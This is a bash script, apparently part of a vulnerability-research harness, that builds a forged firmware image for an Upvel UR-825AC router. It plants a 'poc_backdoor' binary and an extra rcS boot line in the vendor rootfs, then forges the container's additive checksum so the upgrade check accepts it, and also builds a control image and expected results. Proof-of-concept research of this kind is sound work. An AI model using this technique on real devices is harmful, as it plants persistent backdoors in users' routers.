#!/usr/bin/env bash
# Build the forged firmware image for B13-27 (Upvel UR-825AC 12.07.16) from the vendor image + an attacker-modified rootfs.
# Runs on the analysis server (needs 7z/mksquashfs from ~/.conda/envs/iotverify; python3 stdlib only otherwise).
# usage: bash build_evil_image.sh <vendor_firmware.bin> <workdir>
set -eu
umask 077
export PATH=$HOME/.conda/envs/iotverify/bin:$PATH
FW=$1; W=$2; E=$(cd "$(dirname "$0")" && pwd)
mkdir -p "$W/blank"
# 1) rootfs: SquashFS 4.0/lzma (server unsquashfs lacks lzma) -> cut it out, extract with 7z, restore modes/symlinks
dd if="$FW" of="$W/root.sqfs" bs=1M iflag=skip_bytes skip=1350690 status=none
7z l -slt "$W/root.sqfs" > "$W/meta"; 7z x -y -o"$W/rootfs" "$W/root.sqfs" > "$W/extract.log" 2>&1
( cd /tmp && python3 -I "$E/emu/restore.py" "$W" )
# 2) attacker tree = vendor tree + bin/poc_backdoor + one extra line at the end of etc/init.d/rcS (see attacker_tree/)
cp -a "$W/rootfs" "$W/evil_tree"
cp "$E/attacker_tree/poc_backdoor" "$W/evil_tree/bin/poc_backdoor"; cp "$E/attacker_tree/rcS" "$W/evil_tree/etc/init.d/rcS"
chmod 755 "$W/evil_tree/bin/poc_backdoor" "$W/evil_tree/etc/init.d/rcS"
# 3) pack it. xz instead of the vendor lzma: the server mksquashfs has no lzma, and the web path (boa "SinglePostLimit 8096000")
#    needs a small image. image_upgrade never looks inside the rootfs, so the compressor is irrelevant to the flaw.
mksquashfs "$W/evil_tree" "$W/evil_rootfs.sqfs" -comp xz -b 131072 -all-root -no-xattrs -noappend -no-progress > "$W/mksquashfs.log" 2>&1
# 4) forge the container: byte-identical vendor kernel/boot section + attacker rootfs section + 2-byte additive correction
( cd /tmp && python3 -I "$E/rtkfw.py" forge "$FW" "$W/evil_rootfs.sqfs" "$W/poc_evil.bin" )
( cd /tmp && python3 -I "$E/rtkfw.py" control "$W/poc_evil.bin" "$W/poc_bad.bin" )
( cd /tmp && python3 -I "$E/rtkfw.py" expect "$FW" "$W/poc_evil.bin" "$W/blank" > "$W/expected.json" )
md5sum "$W/poc_evil.bin" "$W/poc_bad.bin"
